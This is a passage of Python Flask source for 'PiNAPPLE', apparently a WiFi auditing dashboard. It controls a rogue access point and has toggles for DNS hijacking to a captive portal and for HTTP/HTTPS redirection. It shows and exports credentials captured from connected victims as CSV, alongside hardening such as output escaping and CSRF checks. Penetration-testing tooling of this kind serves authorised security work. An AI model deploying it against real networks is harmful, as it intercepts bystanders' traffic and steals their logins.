#!/usr/bin/env python3
"""PiNAPPLE Dashboard - WiFi Auditing Platform"""
import os, json, re, subprocess, csv, io, datetime, glob, threading, uuid
from functools import wraps
from flask import Flask, request, jsonify, redirect, Response
from werkzeug.security import check_password_hash, generate_password_hash
from markupsafe import escape
from ext_helpers import _kill_proc, _proc_running

app = Flask(__name__)

_cfg_cache = None


def h(s):
    """HTML-escape any value for safe insertion into server-rendered markup.

    Attacker-controlled data (DHCP hostnames, broadcast SSIDs, probe requests,
    captured credentials) flows into the dashboard. Without escaping, a nearby
    device can inject script that runs in the authenticated operator session.
    """
    return str(escape('' if s is None else s))


_MAC_RE = re.compile(r'^([0-9A-Fa-f]{2}:){5}[0-9A-Fa-f]{2}$')

def _valid_mac(mac):
    """Accept a colon-separated MAC, allowing the broadcast address."""
    return bool(_MAC_RE.match((mac or '').strip()))

CONFIG_FILE = '/etc/pinapple/config.json'
CREDS_LOG = '/var/log/pinapple/creds.log'
SCAN_JSON = '/var/log/pinapple/scan.json'
LEASES_FILE = '/var/lib/misc/dnsmasq.leases'
LOG_DIR = '/var/log/pinapple'
HOSTAPD_CONF = '/etc/hostapd/hostapd.conf'
FLAG_INTERNET = '/etc/pinapple/internet_enabled'
FLAG_DNS = '/etc/pinapple/dns_hijack_enabled'
FLAG_PORTAL = '/etc/pinapple/portal_redirect_enabled'
ACTIVE_PORTAL = '/opt/pinapple/portal/index.html'

def load_config():
    global _cfg_cache
    if _cfg_cache:
        return _cfg_cache
    defaults = {
        'username': 'admin',
        'password_hash': generate_password_hash('pinapple'),
        'portal_type': 'creds',
        'mac_randomize': True,
        'must_change_password': True,
    }
    try:
        with open(CONFIG_FILE) as f:
            cfg = json.load(f)
            had_flag = 'must_change_password' in cfg
            for k, v in defaults.items():
                if k not in cfg:
                    cfg[k] = v
            # Existing installs that lack the flag: only force a change if the
            # built-in admin/pinapple credentials still work, so we never nag
            # someone who already set their own password.
            if not had_flag:
                cfg['must_change_password'] = _using_default_creds(cfg)
            _cfg_cache = cfg
            return cfg
    except FileNotFoundError:
        _cfg_cache = defaults
        return defaults
    except Exception as e:
        # Corrupt/unreadable config must NOT silently reset auth to the
        # default admin/pinapple — that is a security downgrade. Surface it.
        print("[ERROR] config load failed, using in-memory defaults:", e)
        _cfg_cache = defaults
        return defaults

def save_config(cfg):
    global _cfg_cache
    os.makedirs('/etc/pinapple', exist_ok=True)
    with open(CONFIG_FILE, 'w') as f:
        json.dump(cfg, f, indent=2)
    _cfg_cache = cfg

def _csrf_ok():
    """Reject cross-site state-changing requests.

    Basic-auth creds are replayed automatically by the browser, so a page on
    a victim device joined to the rogue AP could otherwise drive the attack
    APIs. Same-origin requests carry an Origin/Referer matching our host;
    cross-origin ones do not.
    """
    if request.method in ('GET', 'HEAD', 'OPTIONS'):
        return True
    origin = request.headers.get('Origin')
    if origin:
        return origin.split('://', 1)[-1] == request.host
    referer = request.headers.get('Referer')
    if referer:
        ref_host = referer.split('://', 1)[-1].split('/', 1)[0]
        return ref_host == request.host
    # No Origin/Referer on an unsafe method: block to be safe.
    return False

def _using_default_creds(cfg):
    """True while the shipped admin/pinapple login still works."""
    try:
        return (cfg.get('username') == 'admin'
                and check_password_hash(cfg['password_hash'], 'pinapple'))
    except Exception:
        return False

def require_auth(f):
    @wraps(f)
    def decorated(*args, **kwargs):
        auth = request.authorization
        cfg = load_config()
        if not auth or auth.username != cfg['username'] or \
           not check_password_hash(cfg['password_hash'], auth.password):
            return Response('Authentication required', 401,
                          {'WWW-Authenticate': 'Basic realm="PiNAPPLE"'})
        if not _csrf_ok():
            return Response('Cross-site request blocked', 403)
        # Force the operator off the default password before anything else is
        # reachable — the dashboard can be exposed to the rogue-AP network.
        if cfg.get('must_change_password') and request.endpoint != 'force_setup':
            if request.method in ('GET', 'HEAD'):
                return redirect('/setup')
            return Response('Set a new dashboard password first (open /setup).', 403)
        return f(*args, **kwargs)
    return decorated

def service_status(name):
    r = subprocess.run(['systemctl', 'is-active', name], capture_output=True, text=True)
    return r.stdout.strip() == 'active'

def monitor_mode_active():
    r = subprocess.run(['iw', 'dev', 'wlan1', 'info'], capture_output=True, text=True)
    return 'type monitor' in r.stdout

def get_clients():
    clients = []
    try:
        with open(LEASES_FILE) as f:
            for line in f:
                parts = line.strip().split()
                if len(parts) >= 4:
                    clients.append({
                        'expires': datetime.datetime.fromtimestamp(int(parts[0])).isoformat(),
                        'mac': parts[1], 'ip': parts[2],
                        'hostname': parts[3] if parts[3] != '*' else 'unknown'
                    })
    except Exception:
        pass
    return clients

def get_recon():
    try:
        with open(SCAN_JSON) as f:
            return json.load(f)
    except Exception:
        return []

def get_creds():
    entries = []
    try:
        with open(CREDS_LOG) as f:
            for line in f:
                try:
                    entries.append(json.loads(line.strip()))
                except Exception:
                    pass
    except Exception:
        pass
    return entries

def read_hostapd_conf():
    cfg = {}
    try:
        with open(HOSTAPD_CONF) as f:
            for line in f:
                line = line.strip()
                if '=' in line and not line.startswith('#'):
                    k, v = line.split('=', 1)
                    cfg[k.strip()] = v.strip()
    except Exception:
        pass
    return cfg

def write_hostapd_conf(ssid, channel, mode):
    # Strip anything that could inject extra hostapd directives via newlines,
    # then cap at the 32-byte SSID limit.
    ssid = re.sub(r'[\r\n]', '', str(ssid))[:32]
    try:
        channel = max(1, min(int(channel), 14))
    except (TypeError, ValueError):
        channel = 6
    pwd_line = ''
    if mode == 'wpa2':
        pwd_line = '\nwpa=2\nwpa_passphrase=pinapple123\nwpa_key_mgmt=WPA-PSK\nrsn_pairwise=CCMP'
    conf = "interface=wlan0\ndriver=nl80211\nssid={}\nhw_mode=g\nchannel={}\nieee80211n=1\n".format(ssid, channel)
    conf += "ht_capab=[SHORT-GI-20][DSSS_CCK-40]\nwmm_enabled=1\nauth_algs=1\nignore_broadcast_ssid=0"
    conf += pwd_line + "\n"
    with open(HOSTAPD_CONF, 'w') as f:
        f.write(conf)

NAV = """<aside class="sidebar">
  <div class="sidebar-logo"><div class="logo-icon">&#127821;</div>
    <div><div class="logo-text">PiNAPPLE</div><div class="logo-sub">WiFi Audit Platform</div></div>
  </div>
  <nav>
    <a href="/" class="{ov}"><span class="nav-icon">&#9711;</span> Overview</a>
    <div class="nav-sep">Monitor</div>
    <a href="/clients" class="{cl}"><span class="nav-icon">&#11042;</span> Clients</a>
    <a href="/recon" class="{re}"><span class="nav-icon">&#10792;</span> Recon</a>
    <a href="/creds" class="{cr}"><span class="nav-icon">&#8853;</span> Credentials</a>
    <div class="nav-sep">Access Point</div>
    <a href="/ap-control" class="{ap}"><span class="nav-icon">&#10774;</span> AP Control</a>
    <a href="/settings" class="{se}"><span class="nav-icon">&#9881;</span> Settings</a>
    <a href="/logs" class="{lo}"><span class="nav-icon">&#8801;</span> Logs</a>
    <div class="nav-sep">Attack Tools</div>
    <a href="/wlan1" class="{wl}"><span class="nav-icon">&#9889;</span> WLAN1 Attacks</a>
    <a href="/pineap" class="{pa}"><span class="nav-icon">&#127821;</span> PineAP Suite</a>
    <div class="nav-sep">Intel</div>
    <a href="/loot" class="{lt}"><span class="nav-icon">&#127891;</span> Loot</a>
    <a href="/campaigns" class="{ca}"><span class="nav-icon">&#128241;</span> Campaigns</a>
    <div class="nav-sep">Help</div>
    <a href="/help" class="{hp}"><span class="nav-icon">&#128218;</span> Docs</a>
  </nav>
  <div class="sidebar-footer">admin@pinapple</div>
</aside>"""

CSS = """<style>
:root{--bg:#0d0d1a;--sb:#12122a;--card:#1a1a35;--bdr:#2a2a4a;--acc:#00d4aa;--acc2:#0099ff;
  --danger:#ff4757;--warn:#ffa502;--txt:#e0e0e0;--dim:#888;--grn:#2ed573;--red:#ff4757}
*{margin:0;padding:0;box-sizing:border-box}
body{font-family:-apple-system,BlinkMacSystemFont,'Segoe UI',monospace;background:var(--bg);color:var(--txt);display:flex;min-height:100vh}
.sidebar{width:240px;background:var(--sb);border-right:1px solid var(--bdr);display:flex;flex-direction:column;position:fixed;height:100vh;overflow-y:auto;z-index:100}
.sidebar-logo{padding:24px 20px;border-bottom:1px solid var(--bdr);display:flex;align-items:center;gap:12px}
.logo-icon{width:36px;height:36px;background:var(--acc);border-radius:8px;display:flex;align-items:center;justify-content:center;font-size:1.2rem}
.logo-text{font-weight:700;font-size:1.2rem;color:var(--acc)}.logo-sub{font-size:0.65rem;color:var(--dim)}
nav{padding:12px 0;flex:1}
nav a{display:flex;align-items:center;gap:12px;padding:10px 20px;color:var(--dim);text-decoration:none;font-size:0.875rem;transition:all 0.15s;border-left:3px solid transparent}
nav a:hover{color:var(--txt);background:rgba(0,212,170,0.08)}
nav a.active{color:var(--acc);background:rgba(0,212,170,0.1);border-left-color:var(--acc)}
.nav-icon{font-size:1rem;width:20px;text-align:center}
.sidebar-footer{padding:16px 20px;border-top:1px solid var(--bdr);font-size:0.7rem;color:var(--dim)}
.main{margin-left:240px;flex:1}
.topbar{background:var(--sb);border-bottom:1px solid var(--bdr);padding:16px 32px;display:flex;align-items:center;justify-content:space-between}
.topbar h1{font-size:1.25rem;font-weight:600}
.content{padding:24px 32px}
.cards{display:grid;grid-template-columns:repeat(auto-fill,minmax(200px,1fr));gap:16px;margin-bottom:24px}
.card{background:var(--card);border:1px solid var(--bdr);border-radius:12px;padding:20px;position:relative;overflow:hidden}
.card::before{content:'';position:absolute;top:0;left:0;right:0;height:2px;background:linear-gradient(90deg,var(--acc),var(--acc2))}
.card-title{font-size:0.75rem;color:var(--dim);text-transform:uppercase;letter-spacing:1px;margin-bottom:8px}
.card-value{font-size:2rem;font-weight:700;color:var(--acc)}
.card-sub{font-size:0.75rem;color:var(--dim);margin-top:4px}
.sdot{display:inline-block;width:10px;height:10px;border-radius:50%;margin-right:8px}
.sdot.on{background:var(--grn);box-shadow:0 0 8px var(--grn);animation:pulse 2s infinite}
.sdot.off{background:var(--red)}
@keyframes pulse{0%,100%{opacity:1}50%{opacity:0.5}}
.scrd{display:flex;align-items:center}
.btn{display:inline-flex;align-items:center;gap:8px;padding:8px 16px;border:none;border-radius:8px;cursor:pointer;font-size:0.875rem;font-weight:500;transition:all 0.15s;text-decoration:none}
.btn-acc{background:var(--acc);color:#000}.btn-acc:hover{background:#00b896}
.btn-danger{background:var(--danger);color:white}.btn-danger:hover{background:#cc3a47}
.btn-outline{background:transparent;border:1px solid var(--bdr);color:var(--txt)}.btn-outline:hover{border-color:var(--acc);color:var(--acc)}
.tbtn{padding:6px 14px;border-radius:20px;border:none;cursor:pointer;font-size:0.8rem;font-weight:600;transition:all 0.2s}
.ton{background:var(--grn);color:#000}.toff{background:var(--bdr);color:var(--dim)}
table{width:100%;border-collapse:collapse}
th{padding:12px 16px;text-align:left;font-size:0.75rem;color:var(--dim);text-transform:uppercase;letter-spacing:1px;border-bottom:1px solid var(--bdr)}
td{padding:12px 16px;font-size:0.875rem;border-bottom:1px solid rgba(42,42,74,0.5)}
tr:hover td{background:rgba(0,212,170,0.03)}
.twrap{background:var(--card);border:1px solid var(--bdr);border-radius:12px;overflow:hidden}
.sh{display:flex;align-items:center;justify-content:space-between;margin-bottom:16px}
.st{font-size:0.9rem;font-weight:600;color:var(--txt)}
.badge{padding:2px 8px;border-radius:4px;font-size:0.7rem;font-weight:600}
.bg{background:rgba(46,213,115,0.15);color:var(--grn)}.br{background:rgba(255,71,87,0.15);color:var(--red)}
.bb{background:rgba(0,153,255,0.15);color:var(--acc2)}.bw{background:rgba(255,165,2,0.15);color:var(--warn)}
.fr{display:grid;grid-template-columns:repeat(auto-fill,minmax(200px,1fr));gap:16px;margin-bottom:16px}
.fg{display:flex;flex-direction:column;gap:6px}
.fg label{font-size:0.8rem;color:var(--dim);text-transform:uppercase;letter-spacing:0.5px}
.fg input,.fg select{background:var(--bg);border:1px solid var(--bdr);color:var(--txt);padding:10px 14px;border-radius:8px;font-size:0.875rem;outline:none}
.fg input:focus,.fg select:focus{border-color:var(--acc)}
.log-area{background:#050510;border:1px solid var(--bdr);border-radius:8px;padding:16px;font-family:monospace;font-size:0.8rem;height:500px;overflow-y:auto;white-space:pre-wrap;word-break:break-all}
.le{color:var(--red)}.lw{color:var(--warn)}.li{color:var(--txt)}.ld{color:var(--dim)}
.tg{display:flex;align-items:center;gap:16px;padding:16px;background:var(--card);border:1px solid var(--bdr);border-radius:12px;margin-bottom:12px}
.tl{flex:1}.tl strong{display:block;font-size:0.9rem}.tl span{font-size:0.75rem;color:var(--dim)}
.nav-sep{padding:14px 20px 4px;font-size:0.65rem;color:var(--dim);text-transform:uppercase;letter-spacing:1.5px;font-weight:600}
.res-bar{display:grid;grid-template-columns:repeat(4,1fr);gap:12px;margin-bottom:20px}
.res-card{background:var(--card);border:1px solid var(--bdr);border-radius:10px;padding:14px 16px}
.res-label{font-size:0.7rem;color:var(--dim);text-transform:uppercase;letter-spacing:1px;margin-bottom:4px}
.res-val{font-size:1.5rem;font-weight:700;color:var(--acc);line-height:1}
.res-sub{font-size:0.7rem;color:var(--dim);margin-top:4px}
.res-bar2{height:4px;background:var(--bdr);border-radius:2px;margin-top:8px;overflow:hidden}
.res-fill{height:4px;border-radius:2px;background:linear-gradient(90deg,var(--acc),var(--acc2));transition:width 0.6s}
.tab-bar{display:flex;gap:6px;flex-wrap:wrap;border-bottom:1px solid var(--bdr);padding-bottom:14px;margin-bottom:20px}
.tab-bar .active-tab{background:var(--acc)!important;color:#000!important;border-color:var(--acc)!important}
</style>"""

BASE = """<!DOCTYPE html><html lang="en"><head><meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1.0">
<title>PiNAPPLE &mdash; {title}</title>{css}</head><body>{nav}
<main class="main"><div class="topbar"><h1>{title}</h1>
<span style="font-size:0.75rem;color:var(--dim)" id="clk"></span></div>
<div class="content">{content}</div></main>
<script>
function esc(s){{const d=document.createElement('div');d.textContent=(s==null?'':String(s));return d.innerHTML;}}
function uc(){{document.getElementById('clk').textContent=new Date().toLocaleString();}}
setInterval(uc,1000);uc();
async function api(url,method,body){{
  const o={{method:method||'POST',headers:{{'Content-Type':'application/json'}}}};
  if(body)o.body=JSON.stringify(body);
  const r=await fetch(url,o);return r.json();
}}
</script>{js}</body></html>"""

def page(title, content, active='', js=''):
    acts = {k: '' for k in ['ov','cl','re','cr','ap','lo','se','wl','pa','lt','ca','hp']}
    m = {'overview':'ov','clients':'cl','recon':'re','creds':'cr','ap':'ap','logs':'lo','settings':'se','wl':'wl','pineap':'pa','loot':'lt','campaigns':'ca','help':'hp'}
    if active in m:
        acts[m[active]] = 'active'
    return BASE.format(title=title, css=CSS, nav=NAV.format(**acts), content=content, js=js)

@app.route('/setup', methods=['GET', 'POST'])
@require_auth
def force_setup():
    msg = ''
    if request.method == 'POST':
        cfg = load_config()
        pw = request.form.get('new_password', '')
        pw2 = request.form.get('confirm_password', '')
        if pw != pw2:
            msg = 'Passwords do not match.'
        elif len(pw) < 8:
            msg = 'Password must be at least 8 characters.'
        elif pw == 'pinapple':
            msg = 'Choose something other than the default password.'
        else:
            cfg['password_hash'] = generate_password_hash(pw)
            cfg['must_change_password'] = False
            save_config(cfg)
            return redirect('/')
    err = ('<div style="background:rgba(255,71,87,0.12);border-left:3px solid var(--danger);'
           'padding:10px 14px;border-radius:0 6px 6px 0;margin-bottom:16px;font-size:0.85rem">'
           + h(msg) + '</div>') if msg else ''
    body = ("""<!DOCTYPE html><html lang="en"><head><meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1.0">
<title>PiNAPPLE &mdash; First-Run Setup</title>{css}</head>
<body style="display:flex;align-items:center;justify-content:center">
<div class="card" style="width:100%;max-width:420px">
  <div style="display:flex;align-items:center;gap:12px;margin-bottom:8px">
    <div class="logo-icon">&#127821;</div>
    <div><div class="logo-text">PiNAPPLE</div>
    <div class="logo-sub">First-run security setup</div></div>
  </div>
  <p style="color:var(--dim);font-size:0.85rem;margin:12px 0 20px;line-height:1.6">
    You're still on the default <code>admin/pinapple</code> login. Set a new
    dashboard password before continuing &mdash; this dashboard can be reachable
    from the rogue-AP network.</p>
  {err}
  <form method="POST">
    <div class="fg" style="margin-bottom:12px"><label>New Password</label>
      <input type="password" name="new_password" placeholder="Min 8 characters" required autofocus></div>
    <div class="fg" style="margin-bottom:18px"><label>Confirm Password</label>
      <input type="password" name="confirm_password" placeholder="Re-enter password" required></div>
    <button type="submit" class="btn btn-acc" style="width:100%">Set Password &amp; Continue</button>
  </form>
</div></body></html>""").format(css=CSS, err=err)
    return body

@app.route('/')
@require_auth
def overview():
    ap_ok = service_status('pinapple-ap')
    dhcp_ok = service_status('pinapple-dhcp')
    ng_ok = service_status('nginx')
    mon_ok = monitor_mode_active()
    clients = get_clients()
    i_on = os.path.exists(FLAG_INTERNET)
    d_on = os.path.exists(FLAG_DNS)
    p_on = os.path.exists(FLAG_PORTAL)
    uptime = subprocess.run(['uptime','-p'], capture_output=True, text=True).stdout.strip()
    ssid = read_hostapd_conf().get('ssid','PiNAPPLE')
    r = subprocess.run(['ip','addr','show','eth0'], capture_output=True, text=True)
    eth_ip = next((l.split()[1].split('/')[0] for l in r.stdout.splitlines() if 'inet ' in l), 'N/A')

    def sdot(ok): return '<span class="sdot {}"></span>'.format('on' if ok else 'off')
    def stxt(ok): return '<span style="color:var(--{})">&#9679; {}</span>'.format(
        'grn' if ok else 'red', 'Running' if ok else 'Stopped')

    c = """<div class="cards">
  <div class="card"><div class="card-title">Rogue AP</div>
    <div class="scrd">{ap_d}{ap_t}</div><div class="card-sub">SSID: {ssid}</div></div>
  <div class="card"><div class="card-title">DHCP/DNS</div>
    <div class="scrd">{dh_d}{dh_t}</div><div class="card-sub">dnsmasq</div></div>
  <div class="card"><div class="card-title">Portal (nginx)</div>
    <div class="scrd">{ng_d}{ng_t}</div><div class="card-sub">nginx</div></div>
  <div class="card"><div class="card-title">Monitor</div>
    <div class="scrd">{mn_d}{mn_t}</div><div class="card-sub">wlan1</div></div>
  <div class="card"><div class="card-title">Clients</div>
    <div class="card-value">{cc}</div><div class="card-sub">connected</div></div>
  <div class="card"><div class="card-title">Uptime</div>
    <div class="card-value" style="font-size:0.9rem;padding-top:8px">{up}</div>
    <div class="card-sub">{ip}</div></div>
</div>
<div style="display:grid;grid-template-columns:1fr 1fr;gap:16px">
<div>
<div class="sh"><span class="st">Network Controls</span></div>
<div class="tg"><div class="tl"><strong>Internet Passthrough</strong><span>NAT wlan0 &rarr; eth0</span></div>
  <button class="tbtn {ic}" onclick="tog('internet',this)">{it}</button></div>
<div class="tg"><div class="tl"><strong>DNS Hijack</strong><span>Redirect all DNS to portal</span></div>
  <button class="tbtn {dc}" onclick="tog('dns-hijack',this)">{dt}</button></div>
<div class="tg"><div class="tl"><strong>Portal Redirect</strong><span>Redirect HTTP/HTTPS to portal</span></div>
  <button class="tbtn {pc}" onclick="tog('portal-redirect',this)">{pt}</button></div>
</div>
<div>
<div class="sh"><span class="st">Interfaces</span></div>
<div class="twrap"><table>
<tr><th>Interface</th><th>IP</th><th>Status</th></tr>
<tr><td>eth0</td><td>{eip}</td><td><span class="badge bg">UP</span></td></tr>
<tr><td>wlan0</td><td>10.0.0.1</td><td><span class="badge {apb}">{aps}</span></td></tr>
<tr><td>wlan1</td><td>&mdash;</td><td><span class="badge {mnb}">{mns}</span></td></tr>
</table></div>
</div></div>""".format(
        ap_d=sdot(ap_ok), ap_t=stxt(ap_ok), ssid=h(ssid),
        dh_d=sdot(dhcp_ok), dh_t=stxt(dhcp_ok),
        ng_d=sdot(ng_ok), ng_t=stxt(ng_ok),
        mn_d=sdot(mon_ok), mn_t=stxt(mon_ok),
        cc=len(clients), up=h(uptime), ip=h(eth_ip),
        ic='ton' if i_on else 'toff', it='ON' if i_on else 'OFF',
        dc='ton' if d_on else 'toff', dt='ON' if d_on else 'OFF',
        pc='ton' if p_on else 'toff', pt='ON' if p_on else 'OFF',
        eip=h(eth_ip),
        apb='bg' if ap_ok else 'br', aps='AP' if ap_ok else 'DOWN',
        mnb='bb' if mon_ok else 'br', mns='MONITOR' if mon_ok else 'DOWN')

    c += """<div class="res-bar" id="sysbar" style="margin-top:20px">
  <div class="res-card"><div class="res-label">CPU</div>
    <div class="res-val"><span id="ov-cpu">--</span><span style="font-size:0.85rem;color:var(--dim)">%</span></div>
    <div class="res-bar2"><div class="res-fill" id="ov-cpu-b" style="width:0"></div></div></div>
  <div class="res-card"><div class="res-label">RAM</div>
    <div class="res-val"><span id="ov-ram">--</span><span style="font-size:0.85rem;color:var(--dim)">%</span></div>
    <div class="res-bar2"><div class="res-fill" id="ov-ram-b" style="width:0"></div></div>
    <div class="res-sub" id="ov-ram-mb"></div></div>
  <div class="res-card"><div class="res-label">CPU Temp</div>
    <div class="res-val"><span id="ov-temp">--</span><span style="font-size:0.85rem;color:var(--dim)">C</span></div>
    <div class="res-bar2"><div class="res-fill" id="ov-temp-b" style="width:0;background:linear-gradient(90deg,var(--grn),var(--warn))"></div></div></div>
  <div class="res-card"><div class="res-label">Disk</div>
    <div class="res-val"><span id="ov-disk">--</span><span style="font-size:0.85rem;color:var(--dim)">%</span></div>
    <div class="res-bar2"><div class="res-fill" id="ov-disk-b" style="width:0;background:linear-gradient(90deg,var(--acc2),var(--acc))"></div></div>
    <div class="res-sub" id="ov-disk-sub"></div></div>
</div>"""
    js = """<script>
async function pollSys(){
  try{const d=await(await fetch("/api/sysinfo")).json();
  document.getElementById("ov-cpu").textContent=d.cpu;
  document.getElementById("ov-cpu-b").style.width=Math.min(d.cpu,100)+"%";
  document.getElementById("ov-ram").textContent=d.ram_pct;
  document.getElementById("ov-ram-b").style.width=Math.min(d.ram_pct,100)+"%";
  document.getElementById("ov-ram-mb").textContent=d.ram_mb+"MB / "+d.ram_total_mb+"MB";
  document.getElementById("ov-temp").textContent=d.temp;
  document.getElementById("ov-temp-b").style.width=Math.min(d.temp,100)+"%";
  document.getElementById("ov-disk").textContent=d.disk_pct;
  document.getElementById("ov-disk-b").style.width=Math.min(d.disk_pct,100)+"%";
  document.getElementById("ov-disk-sub").textContent=(d.disk_used||"")+" used, "+(d.disk_free||"")+" free";
  }catch(e){}
}
setInterval(pollSys,5000);pollSys();
async function tog(f,btn){
  const on=btn.classList.contains('ton');
  const act=on?'off':'on';
  const r=await api('/api/toggle/'+f,'POST',{action:act});
  if(r.ok){btn.textContent=act==='on'?'ON':'OFF';btn.className='tbtn '+(act==='on'?'ton':'toff');}
  else alert('Error: '+(r.error||'unknown'));
}
</script>"""
    return page('Overview', c, 'overview', js)

@app.route('/api/toggle/<feature>', methods=['POST'])
@require_auth
def api_toggle(feature):
    data = request.json or {}
    action = data.get('action', 'on')
    try:
        if feature == 'internet':
            subprocess.run(['/usr/local/bin/pinapple-internet', action], check=True)
            if action == 'on':
                open(FLAG_INTERNET, 'w').close()
            else:
                try: os.remove(FLAG_INTERNET)
                except Exception: pass
        elif feature == 'dns-hijack':
            hc = '/etc/pinapple/dnsmasq-hijack.conf'
            if action == 'on':
                with open(hc, 'w') as f: f.write('address=/#/10.0.0.1\n')
                open(FLAG_DNS, 'w').close()
            else:
                with open(hc, 'w') as f: f.write('# DNS hijack disabled\n')
                try: os.remove(FLAG_DNS)
                except Exception: pass
            subprocess.run(['systemctl', 'restart', 'pinapple-dhcp'])
        elif feature == 'portal-redirect':
            subprocess.run(['/usr/local/bin/pinapple-portal', action], check=True)
        else:
            return jsonify({'ok': False, 'error': 'unknown feature'})
        return jsonify({'ok': True, 'action': action})
    except Exception as e:
        return jsonify({'ok': False, 'error': str(e)})

@app.route('/clients')
@require_auth
def clients_page():
    clients = get_clients()
    rows = ''.join('<tr><td><code>{}</code></td><td>{}</td><td>{}</td><td>{}</td></tr>'.format(
        h(c['mac']), h(c['ip']), h(c['hostname']), h(c['expires'])) for c in clients)
    if not rows:
        rows = '<tr><td colspan="4" style="text-align:center;color:var(--dim)">No clients</td></tr>'
    c = """<div class="sh"><span class="st">Connected Clients ({})</span>
<span style="font-size:0.75rem;color:var(--dim)">Auto-refresh 10s</span></div>
<div class="twrap"><table><thead><tr><th>MAC</th><th>IP</th><th>Hostname</th><th>Expires</th></tr></thead>
<tbody id="ct">{}</tbody></table></div>""".format(len(clients), rows)
    js = """<script>
async function rc(){
  const r=await fetch('/api/clients');const d=await r.json();
  const t=document.getElementById('ct');
  if(!d.length){t.innerHTML='<tr><td colspan="4" style="text-align:center;color:var(--dim)">No clients</td></tr>';return;}
  t.innerHTML=d.map(c=>'<tr><td><code>'+esc(c.mac)+'</code></td><td>'+esc(c.ip)+'</td><td>'+esc(c.hostname)+'</td><td>'+esc(c.expires)+'</td></tr>').join('');
}
setInterval(rc,10000);
</script>"""
    return page('Clients', c, 'clients', js)

@app.route('/api/clients')
@require_auth
def api_clients():
    return jsonify(get_clients())

@app.route('/recon')
@require_auth
def recon_page():
    networks = get_recon()
    def eb(enc):
        m = {'Open':'br','WEP':'bw','WPA':'bb','WPA2':'bg'}
        return '<span class="badge {}">{}</span>'.format(m.get(enc,'bb'), h(enc))
    rows = ''.join('<tr><td>{}</td><td><code style="font-size:0.75rem">{}</code></td><td>{}</td><td>{} dBm</td><td>{}</td><td style="font-size:0.75rem;color:var(--dim)">{}</td></tr>'.format(
        h(n.get('ssid','')) or '&lt;hidden&gt;', h(n.get('bssid','')), h(n.get('channel',0)),
        h(n.get('signal',0)), eb(n.get('encryption','Open')), h(n.get('first_seen','')))
        for n in sorted(networks, key=lambda x: x.get('signal',0), reverse=True))
    if not rows:
        rows = '<tr><td colspan="6" style="text-align:center;color:var(--dim)">Scanning...</td></tr>'
    c = """<div class="sh"><span class="st">Nearby Networks ({})</span>
<span style="font-size:0.75rem;color:var(--dim)">Auto-refresh 30s</span></div>
<div class="twrap"><table><thead><tr><th>SSID</th><th>BSSID</th><th>Ch</th><th>Signal</th><th>Enc</th><th>First Seen</th></tr></thead>
<tbody id="rt">{}</tbody></table></div>""".format(len(networks), rows)
    js = """<script>
async function rr(){
  const r=await fetch('/api/recon');const d=await r.json();
  const mc={Open:'br',WEP:'bw',WPA:'bb',WPA2:'bg'};
  const t=document.getElementById('rt');
  if(!d.length){t.innerHTML='<tr><td colspan="6" style="text-align:center;color:var(--dim)">Scanning...</td></tr>';return;}
  t.innerHTML=[...d].sort((a,b)=>b.signal-a.signal).map(n=>'<tr><td>'+(n.ssid?esc(n.ssid):'&lt;hidden&gt;')+'</td><td><code style="font-size:0.75rem">'+esc(n.bssid||'')+'</code></td><td>'+esc(n.channel||0)+'</td><td>'+esc(n.signal||0)+' dBm</td><td><span class="badge '+(mc[n.encryption]||'bb')+'">'+esc(n.encryption||'?')+'</span></td><td style="font-size:0.75rem;color:var(--dim)">'+esc(n.first_seen||'')+'</td></tr>').join('');
}
setInterval(rr,30000);
</script>"""
    return page('Recon', c, 'recon', js)

@app.route('/api/recon')
@require_auth
def api_recon():
    return jsonify(get_recon())

@app.route('/creds')
@require_auth
def creds_page():
    entries = get_creds()
    def fd(e):
        return ', '.join('{}:{}'.format(h(k),h(v)) for k,v in e.get('data',{}).items())
    rows = ''.join('<tr><td style="font-size:0.75rem">{}</td><td>{}</td><td><code style="font-size:0.75rem">{}</code></td><td><span class="badge bb">{}</span></td><td style="font-size:0.8rem">{}</td></tr>'.format(
        h(e.get('timestamp','')), h(e.get('client_ip','')), h(e.get('client_mac','')),
        h(e.get('portal_type','')), fd(e)) for e in entries)
    if not rows:
        rows = '<tr><td colspan="5" style="text-align:center;color:var(--dim)">No credentials captured yet</td></tr>'
    c = """<div class="sh"><span class="st">Captured Credentials ({})</span>
<a href="/api/creds/export" class="btn btn-outline" style="font-size:0.8rem">Export CSV</a></div>
<div class="twrap"><table><thead><tr><th>Timestamp</th><th>IP</th><th>MAC</th><th>Type</th><th>Data</th></tr></thead>
<tbody>{}</tbody></table></div>""".format(len(entries), rows)
    return page('Credentials', c, 'creds')

@app.route('/api/creds/export')
@require_auth
def export_creds():
    entries = get_creds()
    output = io.StringIO()
    w = csv.writer(output)
    w.writerow(['timestamp','client_ip','client_mac','portal_type','data'])
    for e in entries:
        w.writerow([e.get('timestamp',''), e.get('client_ip',''),
                   e.get('client_mac',''), e.get('portal_type',''),
                   json.dumps(e.get('data',{}))])
    output.seek(0)
    return Response(output.getvalue(), mimetype='text/csv',
                   headers={'Content-Disposition': 'attachment; filename=pinapple_creds.csv'})

@app.route('/ap-control', methods=['GET','POST'])
@require_auth
def ap_control():
    msg = ''
    if request.method == 'POST':
        action = request.form.get('action')
        if action == 'start':
            r = subprocess.run(['systemctl','start','pinapple-ap'], capture_output=True, text=True)
            msg = '<span style="color:var(--grn)">AP started.</span>' if r.returncode == 0 else '<span style="color:var(--red)">Error: {}</span>'.format(h(r.stderr))
        elif action == 'stop':
            r = subprocess.run(['systemctl','stop','pinapple-ap'], capture_output=True, text=True)
            msg = '<span style="color:var(--warn)">AP stopped.</span>' if r.returncode == 0 else '<span style="color:var(--red)">Error: {}</span>'.format(h(r.stderr))
        elif action == 'config':
            ssid = request.form.get('ssid','PiNAPPLE')[:32]
            try:
                channel = int(request.form.get('channel',6))
            except (TypeError, ValueError):
                channel = 6
            mode = request.form.get('mode','open')
            txpower = request.form.get('txpower','medium')
            write_hostapd_conf(ssid, channel, mode)
            subprocess.run(['systemctl','restart','pinapple-ap'])
            msg = '<span style="color:var(--grn)">Config updated and AP restarted.</span>'

    cfg = read_hostapd_conf()
    ap_run = service_status('pinapple-ap')
    try:
        with open(HOSTAPD_CONF) as f:
            raw = f.read()
    except Exception:
        raw = '# not found'

    opts = ''.join('<option value="{}" {}>{}</option>'.format(
        i, 'selected' if str(i)==cfg.get('channel','6') else '', i) for i in range(1,14))

    mn = '<div style="padding:12px;background:rgba(0,212,170,0.1);border-radius:8px;margin-bottom:16px">{}</div>'.format(msg) if msg else ''
